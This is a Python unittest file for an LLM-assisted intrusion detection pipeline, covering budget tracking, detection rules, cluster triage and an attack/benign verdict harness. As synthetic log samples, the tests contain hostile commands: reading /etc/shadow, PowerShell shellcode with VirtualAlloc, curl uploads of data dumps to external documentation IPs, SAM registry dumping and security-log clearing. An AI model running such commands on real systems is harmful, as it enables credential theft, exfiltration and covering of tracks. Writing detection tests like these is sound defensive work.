from __future__ import annotations

import json
import tempfile
import threading
import time
import unittest
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from unittest import mock

from submission_agent.config import PipelineConfig, RuntimeEnv
from submission_agent.detectors.universal_rules import evaluate_universal_rules
from submission_agent.graph import EntityCluster, ScenarioEntityGraph
from submission_agent.harness import EvidenceBasket, ForensicToolbox, HarnessRunner
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import LLMResponse, OpenAICompatClient
from submission_agent.novelty import CrossScenarioBaseline, hash_template, ip_class
from submission_agent.pipeline.base import ScenarioRunContext
from submission_agent.pipeline.novelty_cluster import NoveltyClusterAnalyzer, _resolve_clusters
from submission_agent.runner import run_scenarios
from submission_agent.schema import CandidateHit, NormalizedEvent


class TestV7HarnessAndSafety(unittest.TestCase):
    def test_adaptive_budget_tiers_and_atomic_concurrency(self) -> None:
        cfg = PipelineConfig.load(profile="default", environ={})
        self.assertAlmostEqual(cfg.effective_max_budget_cny(3), 3.0)
        self.assertAlmostEqual(cfg.effective_max_budget_cny(21), 21.0)
        self.assertAlmostEqual(cfg.effective_max_budget_cny(30), 21.0)

        cfg_explicit = PipelineConfig.load(profile="default", environ={"AGENT_BUDGET_CNY": "5.5"})
        self.assertAlmostEqual(cfg_explicit.effective_max_budget_cny(21), 5.5)

        b1 = BudgetTracker(max_budget_cny=21.0, total_time_limit_seconds=3300.0, safety_margin_ratio=0.92)
        self.assertEqual(b1.execution_tier(21, scenario_workers=3), 1)
        b2 = BudgetTracker(max_budget_cny=4.0, total_time_limit_seconds=3300.0, safety_margin_ratio=0.92)
        self.assertEqual(b2.execution_tier(21, scenario_workers=3), 2)
        b3 = BudgetTracker(max_budget_cny=1.2, total_time_limit_seconds=3300.0, safety_margin_ratio=0.92)
        self.assertEqual(b3.execution_tier(21, scenario_workers=3), 3)
        b4 = BudgetTracker(max_budget_cny=0.4, total_time_limit_seconds=3300.0, safety_margin_ratio=0.92)
        self.assertEqual(b4.execution_tier(21, scenario_workers=3), 4)

        tight = BudgetTracker(max_budget_cny=1.0, total_time_limit_seconds=600.0, safety_margin_ratio=0.92)
        granted: list[float] = []
        g_lock = threading.Lock()

        def _worker() -> None:
            res = tight.reserve(0.30)
            if res is not None:
                time.sleep(0.01)
                with g_lock:
                    granted.append(res)
                tight.settle(res, "deepseek-v4.1-flash", 50_000, 20_000)

        with ThreadPoolExecutor(max_workers=8) as pool:
            list(pool.map(lambda _: _worker(), range(8)))

        self.assertLessEqual(len(granted), 3)
        self.assertAlmostEqual(tight.reserved_cny, 0.0, places=6)
        self.assertLessEqual(tight.spent_cny, tight.effective_budget_cny)

    def test_client_thread_safety_and_semaphore(self) -> None:
        budget = BudgetTracker(max_budget_cny=21.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(
            base_url="http://localhost:9999/v1",
            api_key="dummy",
            budget=budget,
            max_retries=0,
            max_inflight_requests=2,
        )
        active = 0
        max_seen = 0
        lock = threading.Lock()

        class _FakeResp:
            headers = {"Content-Type": "application/json"}

            def __init__(self, body: bytes) -> None:
                self._body = body

            def __enter__(self) -> _FakeResp:
                return self

            def __exit__(self, *args: object) -> None:
                return None

            def read(self) -> bytes:
                return self._body

        def _fake_urlopen(req: object, timeout: float = 10.0) -> _FakeResp:
            nonlocal active, max_seen
            del timeout
            with lock:
                active += 1
                max_seen = max(max_seen, active)
            try:
                time.sleep(0.03)
                payload = json.loads(req.data.decode("utf-8"))
                msg = payload["messages"][0]["content"]
                if "TIMEOUT" in msg:
                    raise TimeoutError("simulated timeout")
                return _FakeResp(
                    json.dumps(
                        {
                            "choices": [{"message": {"content": '{"verdict":"benign"}'}}],
                            "usage": {"prompt_tokens": 100, "completion_tokens": 20},
                        }
                    ).encode("utf-8")
                )
            finally:
                with lock:
                    active -= 1

        def _run_call(idx: int) -> tuple[bool, bool]:
            text = "TIMEOUT" if idx % 2 == 0 else "OK"
            out = client.chat_completion_outcome(
                model="deepseek-v4.1-flash",
                messages=[{"role": "user", "content": text}],
                reasoning_effort="low",
            )
            return out.timed_out, out.response is not None

        with (
            mock.patch("urllib.request.urlopen", side_effect=_fake_urlopen),
            ThreadPoolExecutor(max_workers=6) as pool,
        ):
            results = list(pool.map(_run_call, range(6)))

        self.assertLessEqual(max_seen, 2)
        for idx, (timed_out, got_resp) in enumerate(results):
            if idx % 2 == 0:
                self.assertTrue(timed_out)
                self.assertFalse(got_resp)
            else:
                self.assertFalse(timed_out)
                self.assertTrue(got_resp)

    def test_cross_scenario_df_protects_sparse_shared_attack_techniques(self) -> None:
        b = CrossScenarioBaseline(num_online_scenarios=21, num_prior_scenarios=3)
        h_sparse_atk = hash_template("shared-attack-cmd")
        h_dense_bg = hash_template("dense-bg-cmd")
        h_ubiquitous_bg = hash_template("ubiquitous-bg-cmd")

        b.per_scenario_counts["s1"] = {h_sparse_atk: 1, h_dense_bg: 8, h_ubiquitous_bg: 1}
        b.online_df[h_sparse_atk] = 5
        b.online_total[h_sparse_atk] = 6

        b.online_df[h_dense_bg] = 6
        b.online_total[h_dense_bg] = 48

        b.online_df[h_ubiquitous_bg] = 11
        b.online_total[h_ubiquitous_bg] = 11

        self.assertFalse(b.is_strong_background("s1", h_sparse_atk))
        self.assertGreater(b.novelty_score("s1", h_sparse_atk), 0.4)

        self.assertTrue(b.is_strong_background("s1", h_dense_bg))
        self.assertEqual(b.novelty_score("s1", h_dense_bg), 0.0)

        self.assertTrue(b.is_strong_background("s1", h_ubiquitous_bg))
        self.assertEqual(b.novelty_score("s1", h_ubiquitous_bg), 0.0)

    def test_rules_shadow_ps4104_exfil_rfc5737_and_defender_exclusion(self) -> None:
        self.assertEqual(ip_class("203.0.113.88"), "ext")
        self.assertEqual(ip_class("198.51.100.77"), "ext")
        self.assertEqual(ip_class("192.0.2.15"), "ext")
        self.assertEqual(ip_class("10.20.30.40"), "int")
        self.assertEqual(ip_class("192.168.1.10"), "int")

        ev_shadow = NormalizedEvent(
            "p1",
            "f",
            1,
            "syslog",
            host="lnx-1",
            event_type="syslog:sudo",
            action="sudo",
            command_line="/usr/bin/cat /etc/shadow",
            summary="syslog:sudo | alice : USER=root ; COMMAND=/usr/bin/cat /etc/shadow",
        )
        self.assertIn("CRED_SHADOW_ACCESS", [h.rule_id for h in evaluate_universal_rules(ev_shadow)])

        ev_4104 = NormalizedEvent(
            "p2",
            "f",
            2,
            "win_xml",
            host="wks-1",
            event_type="WinPS:4104",
            action="4104",
            command_line="[Byte[]]$buf = 0xfc,0x48,0x83,0xe4,0xf0,0xe8,0xc0,0x00; VirtualAlloc(0,$buf.Length,0x3000,0x40)",
        )
        self.assertIn("EXEC_PS4104_MALICIOUS_SCRIPT", [h.rule_id for h in evaluate_universal_rules(ev_4104)])

        ev_exfil_ext = NormalizedEvent(
            "p3",
            "f",
            3,
            "ecar",
            host="web-1",
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/usr/bin/curl",
            command_line="curl -s -T /tmp/db_dump.tar.gz http://203.0.113.88:8080/upload",
        )
        self.assertIn("EXFIL_CMD_UPLOAD", [h.rule_id for h in evaluate_universal_rules(ev_exfil_ext)])

        ev_exfil_int = NormalizedEvent(
            "p4",
            "f",
            4,
            "ecar",
            host="ci-1",
            event_type="eCAR:PROCESS:CREATE",
            action="CREATE",
            image_path="/usr/bin/curl",
            command_line="curl -s -T /tmp/pkg.tar.gz http://10.20.1.5:8081/artifactory/pkg",
        )
        self.assertNotIn("EXFIL_CMD_UPLOAD", [h.rule_id for h in evaluate_universal_rules(ev_exfil_int)])

        ev_defender = NormalizedEvent(
            "p5",
            "f",
            5,
            "ecar",
            host="wks-1",
            event_type="eCAR:MODULE:LOAD",
            action="LOAD",
            image_path=r"C:\Windows\System32\svchost.exe",
            target_path=r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2301.6-0\MpClient.dll",
        )
        self.assertEqual(evaluate_universal_rules(ev_defender), [])

        ev_dcsync = NormalizedEvent(
            "p6",
            "f",
            6,
            "win_security",
            host="dc-1",
            event_type="WinSec:4662",
            action="4662",
            extra={"Properties": "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"},
        )
        self.assertIn("CRED_DCSYNC_REPLICATION", [h.rule_id for h in evaluate_universal_rules(ev_dcsync)])

    def test_p0_bugfixes_compact_fallback_empty_json_and_whitelist(self) -> None:
        graph = ScenarioEntityGraph("benign_compact")
        pid = "pr-weak"
        graph.events[pid] = NormalizedEvent(
            pid,
            "f",
            1,
            "ecar",
            timestamp=100.0,
            host="wks-1",
            event_type="eCAR:PROCESS:CREATE",
            image_path=r"C:\Program Files\Dev\tool.exe",
            command_line="tool.exe --check",
        )
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["wks-1"],
            start_ts=100.0,
            end_ts=100.0,
            score=2.1,
            event_ids=[pid],
            seed_ids=[pid],
            max_rule_score=0.0,
            card_summary="[C001] weak noise",
        )
        c2 = EntityCluster(
            cluster_id="C002",
            hosts=["dc-1"],
            start_ts=105.0,
            end_ts=105.0,
            score=1.5,
            event_ids=["pr-other"],
            seed_ids=["pr-other"],
            max_rule_score=0.0,
            card_summary="[C002] hidden",
        )
        graph.clusters = [c1, c2]
        graph.cluster_by_id = {"C001": c1, "C002": c2}

        self.assertEqual(_resolve_clusters(graph, ["C001", "C002"], allowed_ids={"C001"}), [c1])

        budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
        env = RuntimeEnv("ans", "data", "http://localhost:9999/v1", "k", ["deepseek-v4.1-flash"])
        cfg = PipelineConfig.load(profile="default")
        ctx = ScenarioRunContext(
            scenario_name="benign_compact",
            index_path=Path("x"),
            data_dir=Path("y"),
            config=cfg,
            runtime_env=env,
            budget=budget,
            llm_client=client,
            scenario_budget_cny=0.5,
            scenario_time_limit_seconds=120.0,
        )

        analyzer = NoveltyClusterAnalyzer()
        with mock.patch.object(client, "chat_completion", return_value=None):
            pred, _, _ = analyzer._run_llm_adjudication(
                ctx=ctx,
                graph=graph,
                max_clusters=75,
                max_events=120,
                ta_limit=3,
                max_physical_ids=260,
                min_time_for_llm=20.0,
            )
        self.assertIsNone(pred)

        empty_resp = LLMResponse("{}", "deepseek-v4.1-flash", "low", 100, 10, 0.001, {})
        with mock.patch.object(client, "chat_completion", return_value=empty_resp):
            pred_empty, _, _ = analyzer._run_llm_adjudication(
                ctx=ctx,
                graph=graph,
                max_clusters=75,
                max_events=120,
                ta_limit=3,
                max_physical_ids=260,
                min_time_for_llm=20.0,
            )
        self.assertIsNone(pred_empty)

        det = analyzer._emit_deterministic(graph=graph, ta_limit=3, max_physical_ids=260)
        self.assertEqual(det.physical_id_set, [])
        self.assertEqual(det.ta_physical_ids, {})

    def test_stratified_clusters_and_forensic_toolbox(self) -> None:
        graph = ScenarioEntityGraph("strat_test")
        graph.ip_to_host = {"10.0.0.10": "wks-1", "10.0.0.20": "srv-2"}
        graph.host_to_ips = {"wks-1": {"10.0.0.10"}, "srv-2": {"10.0.0.20"}}
        graph.endpoint_hosts = {"wks-1", "srv-2", "lnx-3"}

        for i in range(1, 91):
            pid = f"pr-{i:03d}"
            host = "wks-1" if i <= 75 else ("srv-2" if i <= 85 else "lnx-3")
            src = "bash_history" if i >= 86 else ("zeek_http" if i == 80 else "ecar")
            ev = NormalizedEvent(
                pid,
                "f",
                i,
                src,
                timestamp=1000.0 + i * 10.0,
                host=host,
                event_type="bash_history" if src == "bash_history" else "eCAR:PROCESS:CREATE",
                command_line="curl -T /tmp/loot.tgz http://203.0.113.99/up" if i == 88 else f"cmd-{i}",
                dst_ip="10.0.0.20" if i == 5 else ("203.0.113.99" if i == 88 else ""),
                dst_port="5985" if i == 5 else "",
            )
            if i == 5:
                ev.event_type = "eCAR:FLOW:CONNECT"
            graph.events[pid] = ev
            c = EntityCluster(
                cluster_id=f"C{i:03d}",
                hosts=[host],
                start_ts=ev.timestamp,
                end_ts=ev.timestamp,
                score=10.0 - i * 0.08,
                event_ids=[pid],
                seed_ids=[pid],
                max_novelty=0.95 if i >= 86 else 0.5,
                has_novel_image=(i == 82),
                modalities=[src],
                card_summary=f"[C{i:03d}] host={host} src={src} | {ev.command_line}",
            )
            graph.clusters.append(c)
            graph.cluster_by_id[c.cluster_id] = c

        strat = graph.select_stratified_clusters(max_clusters=75)
        strat_ids = {c.cluster_id for c in strat}
        self.assertEqual(len(strat), 75)
        self.assertTrue(any(c.hosts == ["srv-2"] for c in strat))
        self.assertTrue(any(c.hosts == ["lnx-3"] for c in strat))
        self.assertIn("C082", strat_ids)

        basket = EvidenceBasket(graph)
        basket.register_visible_clusters(strat_ids, is_initial=True)
        tools = ForensicToolbox(graph, basket)

        res = tools.execute_batch(
            [
                {"tool": "search_indicator", "args": {"indicator": "203.0.113.99"}},
                {"tool": "search_indicator", "args": {"indicator": "203.0.113.99"}},
                {"tool": "trace_lateral_links", "args": {"host": "wks-1"}},
                {"tool": "search_host_timeline", "args": {"host": "lnx-3", "center_ts": 1880.0, "window_seconds": 60}},
            ]
        )
        self.assertEqual(res.executed_calls, 3)
        self.assertEqual(res.cached_calls, 1)
        self.assertIn("DUPLICATE QUERY SKIPPED", res.rendered_text)
        self.assertIn("203.0.113.99", res.rendered_text)
        self.assertIn("dst_host=srv-2", res.rendered_text)
        self.assertIn("C088", basket.visible_cluster_ids)

        out_inspect, _, _ = tools.inspect_cluster(cluster_id="C088")
        self.assertIn("C088", out_inspect)
        self.assertIn("C088", basket.inspected_cluster_ids)

        short_err, _, _ = tools.search_indicator(indicator="ab")
        self.assertIn("at least 3 characters", short_err)

    def test_three_loop_harness_discovery_verifier_arbiter_and_ta(self) -> None:
        graph = ScenarioEntityGraph("multistage_harness")
        graph.endpoint_hosts = {"wks-1", "srv-2"}
        for i in range(1, 7):
            pid = f"pr-{i}"
            host = "wks-1" if i <= 3 else "srv-2"
            ev = NormalizedEvent(
                pid,
                "f",
                i,
                "ecar" if i % 2 else "sysmon",
                timestamp=1000.0 + i * 30.0,
                host=host,
                event_type="eCAR:PROCESS:CREATE" if i % 2 else "Sysmon:1",
                command_line="powershell -enc SQBFAFgA" if i == 1 else ("reg save hklm\\sam C:\\sam" if i == 4 else f"step-{i}"),
            )
            graph.events[pid] = ev
            if i == 1:
                graph.rule_hits_by_id[pid] = [CandidateHit(pid, "u", "EXEC_PS_ENCODED", 0.94, ("TA0002", "TA0005"))]
            elif i == 4:
                graph.rule_hits_by_id[pid] = [CandidateHit(pid, "u", "CRED_DUMP_AND_LSASS", 0.95, ("TA0006",))]
            c = EntityCluster(
                cluster_id=f"C{i:03d}",
                hosts=[host],
                start_ts=ev.timestamp,
                end_ts=ev.timestamp,
                score=7.0 - i * 0.5,
                event_ids=[pid],
                seed_ids=[pid],
                rule_hits=list(graph.rule_hits_by_id.get(pid, [])),
                max_rule_score=0.95 if i in {1, 4} else 0.3,
                has_novel_image=(i in {1, 4}),
                modalities=[ev.source_type],
                card_summary=f"[C{i:03d}] host={host} | {ev.command_line}",
            )
            graph.clusters.append(c)
            graph.cluster_by_id[c.cluster_id] = c

        budget = BudgetTracker(max_budget_cny=21.0, total_time_limit_seconds=3300.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
        env = RuntimeEnv("ans", "data", "http://localhost:9999/v1", "k", ["deepseek-v4.1-flash", "glm-5.3-flash"])
        cfg = PipelineConfig.load(profile="default")
        ctx = ScenarioRunContext(
            scenario_name="multistage_harness",
            index_path=Path("x"),
            data_dir=Path("y"),
            config=cfg,
            runtime_env=env,
            budget=budget,
            llm_client=client,
            scenario_budget_cny=1.0,
            scenario_time_limit_seconds=360.0,
        )

        seq = [
            LLMResponse(
                '{"action":"query","calls":[{"tool":"inspect_cluster","args":{"cluster_id":"C001"}},{"tool":"search_indicator","args":{"indicator":"hklm"}}]}',
                "deepseek-v4.1-flash",
                "low",
                500,
                100,
                0.002,
                {
                    "action": "query",
                    "calls": [
                        {"tool": "inspect_cluster", "args": {"cluster_id": "C001"}},
                        {"tool": "search_indicator", "args": {"indicator": "hklm"}},
                    ],
                },
            ),
            LLMResponse(
                '{"action":"finalize","verdict":"attack","confirmed_clusters":["C001","C004"],"attack_chain_summary":"PS cradle then SAM dump on srv-2","confidence":0.92}',
                "deepseek-v4.1-flash",
                "low",
                700,
                120,
                0.003,
                {
                    "action": "finalize",
                    "verdict": "attack",
                    "confirmed_clusters": ["C001", "C004"],
                    "attack_chain_summary": "PS cradle then SAM dump on srv-2",
                    "confidence": 0.92,
                },
            ),
            LLMResponse(
                '{"action":"finalize","verdict":"attack","confirmed_clusters":["C001","C004"],"attack_chain_summary":"Verified C001 + C004","confidence":0.95}',
                "deepseek-v4.1-flash",
                "high",
                900,
                150,
                0.005,
                {
                    "action": "finalize",
                    "verdict": "attack",
                    "confirmed_clusters": ["C001", "C004"],
                    "attack_chain_summary": "Verified C001 + C004",
                    "confidence": 0.95,
                },
            ),
            LLMResponse(
                '{"action":"verdict","verdict":"attack","confirmed_clusters":["C001","C004","C002"],"objections":[],"confidence":0.93}',
                "deepseek-v4.1-flash",
                "low",
                600,
                90,
                0.002,
                {
                    "action": "verdict",
                    "verdict": "attack",
                    "confirmed_clusters": ["C001", "C004", "C002"],
                    "objections": [],
                    "confidence": 0.93,
                },
            ),
            LLMResponse(
                '{"tactics":[{"ta":"TA0002","confidence":0.95,"evidence_aliases":["E1"]},{"ta":"TA0005","confidence":0.90,"evidence_aliases":["E1"]},{"ta":"TA0006","confidence":0.96,"evidence_aliases":["E2"]}]}',
                "deepseek-v4.1-flash",
                "high",
                600,
                120,
                0.003,
                {
                    "tactics": [
                        {"ta": "TA0002", "confidence": 0.95, "evidence_aliases": ["E1"]},
                        {"ta": "TA0005", "confidence": 0.90, "evidence_aliases": ["E1"]},
                        {"ta": "TA0006", "confidence": 0.96, "evidence_aliases": ["E2"]},
                    ]
                },
            ),
        ]

        runner = HarnessRunner(
            ctx=ctx,
            graph=graph,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=3,
            max_events=120,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 360.0,
        )
        with mock.patch.object(client, "chat_completion", side_effect=seq):
            pred, calls, _ = runner.run()

        self.assertIsNotNone(pred)
        assert pred is not None
        self.assertEqual(pred.physical_id_set, ["pr-1", "pr-4"])
        self.assertEqual(sorted(pred.ta_physical_ids.keys()), ["TA0002", "TA0005", "TA0006"])
        self.assertEqual(calls, 5)
        self.assertEqual(pred.metadata.get("verifier"), "agree_attack")

        disagree_seq = [
            LLMResponse(
                '{"action":"finalize","verdict":"attack","confirmed_clusters":["C001"],"attack_chain_summary":"Suspicious","confidence":0.75}',
                "deepseek-v4.1-flash",
                "low",
                500,
                80,
                0.002,
                {"action": "finalize", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.75},
            ),
            LLMResponse(
                '{"action":"finalize","verdict":"attack","confirmed_clusters":["C001"],"attack_chain_summary":"Still suspicious","confidence":0.75}',
                "deepseek-v4.1-flash",
                "high",
                600,
                80,
                0.003,
                {"action": "finalize", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.75},
            ),
            LLMResponse(
                '{"action":"verdict","verdict":"benign","confirmed_clusters":[],"objections":["Routine admin script"],"confidence":0.92}',
                "deepseek-v4.1-flash",
                "low",
                500,
                80,
                0.002,
                {"action": "verdict", "verdict": "benign", "confirmed_clusters": [], "objections": ["Routine admin script"], "confidence": 0.92},
            ),
            LLMResponse(
                '{"verdict":"benign","confirmed_clusters":[],"reasoning_summary":"Confirmed benign admin activity","confidence":0.94}',
                "deepseek-v4.1-flash",
                "high",
                600,
                80,
                0.003,
                {"verdict": "benign", "confirmed_clusters": [], "confidence": 0.94},
            ),
        ]
        runner2 = HarnessRunner(
            ctx=ctx,
            graph=graph,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=6,
            max_events=120,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 360.0,
        )
        with mock.patch.object(client, "chat_completion", side_effect=disagree_seq):
            pred2, _, _ = runner2.run()
        self.assertIsNotNone(pred2)
        assert pred2 is not None
        self.assertEqual(pred2.physical_id_set, [])
        self.assertEqual(pred2.metadata.get("arbiter"), "benign")

        anytime_seq = [
            LLMResponse(
                '{"action":"finalize","verdict":"attack","confirmed_clusters":["C001","C004"],"confidence":0.9}',
                "deepseek-v4.1-flash",
                "low",
                500,
                80,
                0.002,
                {"action": "finalize", "verdict": "attack", "confirmed_clusters": ["C001", "C004"], "confidence": 0.9},
            ),
        ] + [None] * 12
        runner3 = HarnessRunner(
            ctx=ctx,
            graph=graph,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=6,
            max_events=120,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 360.0,
        )
        with mock.patch.object(client, "chat_completion", side_effect=anytime_seq):
            pred3, _, _ = runner3.run()
        self.assertIsNotNone(pred3)
        assert pred3 is not None
        self.assertEqual(pred3.physical_id_set, ["pr-1", "pr-4"])

        def benign_resp(effort: str) -> LLMResponse:
            data = {"action": "finalize", "verdict": "benign", "confirmed_clusters": [], "confidence": 0.8}
            return LLMResponse(json.dumps(data), "deepseek-v4.1-flash", effort, 500, 60, 0.002, data)

        def audit_resp(verdict: str) -> LLMResponse:
            data = {"action": "verdict", "verdict": verdict, "confirmed_clusters": ["C001"] if verdict == "attack" else [], "confidence": 0.9}
            return LLMResponse(json.dumps(data), "deepseek-v4.1-flash", "high", 500, 60, 0.002, data)

        for audit_verdict, expected in (("attack", ["pr-1"]), ("benign", [])):
            runner4 = HarnessRunner(
                ctx=ctx,
                graph=graph,
                tier=1,
                ta_limit=3,
                max_physical_ids=260,
                max_clusters=6,
                max_events=120,
                min_time_for_llm=20.0,
                scenario_deadline=time.monotonic() + 360.0,
            )
            seq4 = [benign_resp("low"), benign_resp("high"), audit_resp(audit_verdict), None, None, None]
            with mock.patch.object(client, "chat_completion", side_effect=seq4):
                pred4, _, _ = runner4.run()
            assert pred4 is not None
            self.assertEqual(pred4.physical_id_set, expected)

    def test_host_cohesion_filter_prunes_unlinked_routine_host_and_keeps_lateral(self) -> None:
        graph = ScenarioEntityGraph("cohesion")
        graph.ip_to_host = {"10.0.0.5": "web-01", "10.0.0.2": "dc-01", "10.0.0.9": "srv-9", "10.0.0.21": "wks-21"}

        def add(pid: str, host: str, ts: float, **kw: str) -> None:
            graph.events[pid] = NormalizedEvent(pid, "f", 1, kw.pop("source_type", "ecar"), timestamp=ts, host=host, **kw)

        add("a1", "web-01", 1000.0, event_type="eCAR:PROCESS:CREATE", command_line="rundll32 evil.dll")
        graph.rule_hits_by_id["a1"] = [CandidateHit("a1", "u", "EVASION_DLL_STAGING_SYSTEM", 0.88, ("TA0005",))]
        add("a2", "web-01", 1010.0, event_type="eCAR:FLOW:CONNECT", src_ip="10.0.0.5", dst_ip="10.0.0.9", dst_port="5985")
        add("b1", "srv-9", 1030.0, event_type="eCAR:PROCESS:CREATE", command_line="wsmprovhost.exe")
        add("d1", "dc-01", 1200.0, event_type="eCAR:USER_SESSION:LOGIN", src_ip="10.0.0.21")
        add("d2", "dc-01", 1205.0, event_type="eCAR:PROCESS:CREATE", command_line="dsquery user")
        graph.rule_hits_by_id["d1"] = [CandidateHit("d1", "u", "LATERAL_WINRM_SESSION", 0.80, ("TA0008",))]
        for i in range(20):
            add(f"r{i}", "web-01", 900.0 + i, event_type="eCAR:FLOW:CONNECT", src_ip="10.0.0.5", dst_ip="10.0.0.2", dst_port="445")

        kept, pruned = graph.host_cohesion_filter(["a1", "a2", "b1", "d1", "d2"])
        self.assertEqual(pruned, {"dc-01"})
        self.assertEqual(kept, ["a1", "a2", "b1"])

        kept_single, pruned_single = graph.host_cohesion_filter(["a1", "a2"])
        self.assertEqual(pruned_single, set())
        self.assertEqual(kept_single, ["a1", "a2"])

    def test_concurrent_runner_writes_all_predictions_and_done(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            data_root = root / "data"
            ans_root = root / "ans"
            for idx in range(1, 5):
                sdir = data_root / f"scen_{idx}"
                hdir = sdir / "data" / "WKS-01.example.local"
                hdir.mkdir(parents=True)
                (hdir / "ecar.json").write_text(
                    json.dumps(
                        {
                            "timestamp_ms": 1704100000000 + idx * 1000,
                            "hostname": "WKS-01",
                            "object": "PROCESS",
                            "action": "CREATE",
                            "objectID": f"oid-{idx}",
                            "pid": 100 + idx,
                            "principal": "alice",
                            "properties": {
                                "image_path": r"C:\Windows\System32\wevtutil.exe",
                                "command_line": "wevtutil.exe cl Security",
                            },
                        }
                    )
                    + "\n",
                    encoding="utf-8",
                )
                (sdir / "Label_Index.json").write_text(
                    json.dumps({f"pr-{idx}": {"filepath": "data/WKS-01.example.local/ecar.json", "linenumber": 1}}),
                    encoding="utf-8",
                )

            cfg = PipelineConfig.load(profile="rule_only")
            cfg.scenario_workers = 3
            cfg.detectors["use_a_board_prior"] = False
            env = RuntimeEnv(str(ans_root), str(data_root), "", "", [])
            code, meta = run_scenarios(data_root=data_root, answer_root=ans_root, config=cfg, runtime_env=env)
            self.assertEqual(code, 0)
            self.assertEqual(len(meta), 4)
            self.assertTrue((ans_root / "done.txt").is_file())
            for idx in range(1, 5):
                pred = json.loads((ans_root / f"scen_{idx}" / "predict.json").read_text(encoding="utf-8"))
                self.assertEqual(pred["physical_id_set"], [f"pr-{idx}"])


if __name__ == "__main__":
    unittest.main()
